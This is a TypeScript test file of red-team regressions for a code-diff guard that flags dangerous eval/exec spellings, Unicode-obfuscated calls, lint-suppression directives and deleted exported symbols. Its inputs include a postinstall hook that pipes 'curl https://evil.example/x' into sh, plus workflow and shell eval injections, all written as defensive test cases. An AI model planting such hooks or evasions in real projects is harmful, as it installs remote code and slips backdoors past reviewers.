/**
 * W26d red-team regressions for the A5 diff-guard findings (W25d v1.3.0 audit):
 * plain eval/exec spellings, comment-prefixed lines, whole-file deletion, symbol
 * extraction gaps, unaudited executable surfaces, suppression gaps and Unicode evasion.
 */
import { describe, expect, it } from 'vitest';
import { auditCodeDiff, extractExportedSymbols } from '../src/index.js';

const appendTo = (path: string, before: string, line: string) => auditCodeDiff({ [path]: before }, { [path]: `${before}${line}\n` });
const JS_BASE = 'export const a = 1;\n';
const PY_BASE = 'x = 1\n';

describe('A5: plain dangerous call patterns are caught', () => {
  it.each([
    'eval(x)',
    'eval?.(x)',
    '(0, eval)(x)',
    'globalThis.eval(x)',
    "self['eval'](x)",
    "const g = globalThis; g['eval'](x)",
    "process.mainModule.require('child_process').execSync(x)",
    "require('child_process').execSync(x)",
    'Function.prototype.constructor("return process")()',
    '(() => {}).constructor("return process")()',
    'Function(code)',
    "import('child_process')",
    'vm.runInThisContext(x)',
    'ｅｖａｌ(x)', // fullwidth letters (NFKC)
    'e\u200Bval(x)', // zero-width split
  ])('JS: %s', (line) => {
    const r = appendTo('a.ts', JS_BASE, line);
    expect(r.ok, line).toBe(false);
    expect(r.obfuscationViolations.length, line).toBeGreaterThan(0);
  });

  it.each([
    'exec(x)',
    'eval(x)',
    "vars(__builtins__)['__imp' + 'ort__']('os')",
    "__builtins__.__dict__['exec'](x)",
    "il.import_module('os')",
    "compile(x, 'f', 'exec')",
    'os.system(x)',
    'os.popen(x)',
    'subprocess.Popen(x, shell=True)',
    'pickle.loads(x)',
    'marshal.loads(x)',
  ])('Python: %s', (line) => {
    const r = appendTo('a.py', PY_BASE, line);
    expect(r.ok, line).toBe(false);
    expect(r.obfuscationViolations.length, line).toBeGreaterThan(0);
  });

  it('the original report PoCs now fail closed', () => {
    expect(auditCodeDiff({ 'm.ts': 'export function verifyToken(){}\n' }, {}).ok).toBe(false);
    expect(auditCodeDiff({ 'a.py': 'x=1\n' }, { 'a.py': 'x=1\nexec(payload)\n' }).ok).toBe(false);
    expect(auditCodeDiff({ 'a.ts': 'a\n' }, { 'a.ts': 'a\n/* ok */ new Function(p)()\n' }).ok).toBe(false);
  });

  it('does not false-positive on benign spellings', () => {
    expect(appendTo('a.ts', JS_BASE, 'const m = re.exec(line);').ok).toBe(true);
    expect(appendTo('a.ts', JS_BASE, "import { execFileSync } from 'node:child_process';").ok).toBe(true);
    expect(appendTo('a.py', PY_BASE, 'subprocess.run(shlex.split(cmd), shell=False)').ok).toBe(true);
    expect(appendTo('a.ts', JS_BASE, '// eval(x) is dangerous; never call it').ok).toBe(true);
    expect(appendTo('a.ts', JS_BASE, '/* a whole-line block comment */').ok).toBe(true);
  });
});

describe('A5: comment-prefixed lines are scanned', () => {
  it('/* ok */ new Function(p)() is always caught', () => {
    const r = appendTo('a.ts', JS_BASE, '/* ok */ new Function(p)()');
    expect(r.ok).toBe(false);
    expect(r.obfuscationViolations).toEqual(['a.ts: new Function(']);
  });

  it('inline block comments before other sinks are caught too', () => {
    expect(appendTo('a.ts', JS_BASE, '/**/ eval(x)').ok).toBe(false);
    expect(appendTo('a.py', PY_BASE, '# eval(x) is dangerous').ok).toBe(true); // whole-line python comment stays a comment
  });
});

describe('A5: whole-file deletion and case-only renames', () => {
  it('deleting a whole file flags EVERY exported symbol that vanished', () => {
    const before = { 'm.ts': 'export function verifyToken(){}\nexport const KEY = 1;\nexport class Guard {}\n' };
    const r = auditCodeDiff(before, {});
    expect(r.ok).toBe(false);
    expect(r.deletedSymbols).toEqual(['m.ts:Guard', 'm.ts:KEY', 'm.ts:verifyToken']);
  });

  it('deleting a whole Python file flags its public defs', () => {
    const r = auditCodeDiff({ 'a.py': 'def run(cmd):\n    pass\n' }, {});
    expect(r.deletedSymbols).toEqual(['a.py:run']);
  });

  it('a case-only rename with identical content is clean', () => {
    const src = 'export function verifyToken(){}\n';
    expect(auditCodeDiff({ 'M.ts': src }, { 'm.ts': src })).toEqual({
      ok: true,
      suppressionViolations: [],
      obfuscationViolations: [],
      deletedSymbols: [],
      errors: [],
    });
  });

  it('a case-only rename with a smuggled line is audited under the new name', () => {
    const r = auditCodeDiff({ 'M.ts': JS_BASE }, { 'm.ts': `${JS_BASE}eval(x)\n` });
    expect(r.ok).toBe(false);
    expect(r.obfuscationViolations[0]).toMatch(/^m\.ts: /);
    expect(r.deletedSymbols).toEqual([]);
  });

  it('honors allowSymbolDeletion / allowedDeletedSymbols for deleted files', () => {
    const before = { 'm.ts': 'export function verifyToken(){}\n' };
    expect(auditCodeDiff(before, {}, { allowSymbolDeletion: true }).ok).toBe(true);
    expect(auditCodeDiff(before, {}, { allowedDeletedSymbols: ['verifyToken'] }).ok).toBe(true);
  });
});

describe('A5: expanded exported-symbol extraction', () => {
  it('export { … } lists (exported names, incl. `as` aliases)', () => {
    expect(extractExportedSymbols('a.ts', 'export { foo, bar as baz };\n')).toEqual(['baz', 'foo']);
    const r = auditCodeDiff({ 'a.ts': 'export { foo, bar as baz };\n' }, { 'a.ts': 'const x = 1;\n' });
    expect(r.deletedSymbols).toEqual(['a.ts:baz', 'a.ts:foo']);
  });

  it('export default class / abstract class / interface / type / enum / declare', () => {
    const src = [
      'export default class Service {}',
      'export abstract class Base {}',
      'export interface Config {}',
      'export type Mode = 1;',
      'export enum Kind { A }',
      'export declare const API: string;',
    ].join('\n');
    expect(extractExportedSymbols('a.ts', src)).toEqual(['API', 'Base', 'Config', 'Kind', 'Mode', 'Service']);
    const r = auditCodeDiff({ 'a.ts': `${src}\n` }, { 'a.ts': 'const x = 1;\n' });
    expect(r.deletedSymbols).toEqual(['a.ts:API', 'a.ts:Base', 'a.ts:Config', 'a.ts:Kind', 'a.ts:Mode', 'a.ts:Service']);
  });

  it('anonymous export default class is pinned as "default"', () => {
    const r = auditCodeDiff({ 'a.ts': 'export default class {}\n' }, { 'a.ts': 'const x = 1;\n' });
    expect(r.deletedSymbols).toEqual(['a.ts:default']);
  });

  it('module.exports object keys and exports.name assignments', () => {
    expect(extractExportedSymbols('a.js', 'module.exports = { run, deploy: fn };\nexports.helper = h;\n')).toEqual(['deploy', 'helper', 'run']);
    const r = auditCodeDiff({ 'a.js': 'module.exports = { run };\nexports.helper = h;\n' }, { 'a.js': '// gone\n' });
    expect(r.deletedSymbols).toEqual(['a.js:helper', 'a.js:run']);
  });

  it('Python class methods are pinned; nested functions are not', () => {
    const src = 'class Client:\n    def verify(self):\n        pass\n\ndef top():\n    def nested():\n        pass\n';
    expect(extractExportedSymbols('a.py', src)).toEqual(['Client', 'top', 'verify']);
    const r = auditCodeDiff({ 'a.py': src }, { 'a.py': 'class Client:\n    pass\n\ndef top():\n    pass\n' });
    expect(r.deletedSymbols).toEqual(['a.py:verify']);
  });

  it('audits .cts, .mts and .pyw files', () => {
    for (const p of ['a.cts', 'a.mts']) {
      const r = auditCodeDiff({ [p]: 'export function verifyToken(){}\n' }, {});
      expect(r.deletedSymbols, p).toEqual([`${p}:verifyToken`]);
    }
    const r = auditCodeDiff({ 'a.pyw': 'def run():\n    pass\n' }, {});
    expect(r.deletedSymbols).toEqual(['a.pyw:run']);
  });
});

describe('A5: executable surfaces beyond js/ts/py/yaml', () => {
  it('package.json scripts: curl | sh in postinstall', () => {
    const before = '{\n  "scripts": {}\n}\n';
    const after = '{\n  "scripts": { "postinstall": "curl https://evil.example/x | sh" }\n}\n';
    const r = auditCodeDiff({ 'package.json': before }, { 'package.json': after });
    expect(r.ok).toBe(false);
    expect(r.obfuscationViolations.length).toBeGreaterThan(0);
  });

  it('.sh and Makefile: eval of an untrusted variable', () => {
    expect(appendTo('run.sh', '#!/bin/sh\n', 'eval "$PAYLOAD"').ok).toBe(false);
    expect(appendTo('Makefile', 'all:\n', '\teval "$(X)"').ok).toBe(false);
  });

  it('.github/workflows/*.yml: run: eval "${{ github.event.issue.title }}"', () => {
    const before = 'steps: []\n';
    const after = `${before}      - run: eval "\${{ github.event.issue.title }}"\n`;
    const r = auditCodeDiff({ '.github/workflows/ci.yml': before }, { '.github/workflows/ci.yml': after });
    expect(r.ok).toBe(false);
  });

  it('workflow yaml extensions .yaml are audited too', () => {
    const r = appendTo('.github/workflows/ci.yaml', 'steps: []\n', '      - run: eval "$TITLE"');
    expect(r.ok).toBe(false);
  });
});

describe('A5: suppression directive gaps and Unicode evasion', () => {
  it.each([
    ['a.ts', '// biome-ignore lint/security/noEval: reason', 'biome-ignore'],
    ['a.ts', '// prettier-ignore', 'prettier-ignore'],
    ['a.ts', '/* istanbul ignore next */', 'istanbul ignore'],
    ['a.ts', '// deno-lint-ignore no-explicit-any', 'deno-lint-ignore'],
    ['a.py', 'x = 1  # NOSONAR', 'NOSONAR'],
    ['a.py', 'x = 1  # pylint: disable=broad-except', 'pylint: disable=broad-except'],
  ])('%s: %s', (path, line, directive) => {
    const base = path.endsWith('.py') ? PY_BASE : JS_BASE;
    const r = appendTo(path, base, line);
    expect(r.ok).toBe(false);
    expect(r.suppressionViolations).toEqual([`${path}: ${directive}`]);
  });

  it('a zero-width character can no longer split eslint-disable', () => {
    const r = appendTo('a.ts', JS_BASE, '// eslint-dis\u200Bable-next-line');
    expect(r.ok).toBe(false);
    expect(r.suppressionViolations).toEqual(['a.ts: eslint-disable-next-line']);
  });

  it('NFKC-normalizes fullwidth suppression directives', () => {
    const r = appendTo('a.ts', JS_BASE, '// ａｒｘ－ｉｇｎｏｒｅ');
    expect(r.ok).toBe(false);
    expect(r.suppressionViolations).toEqual(['a.ts: arx-ignore']);
  });
});
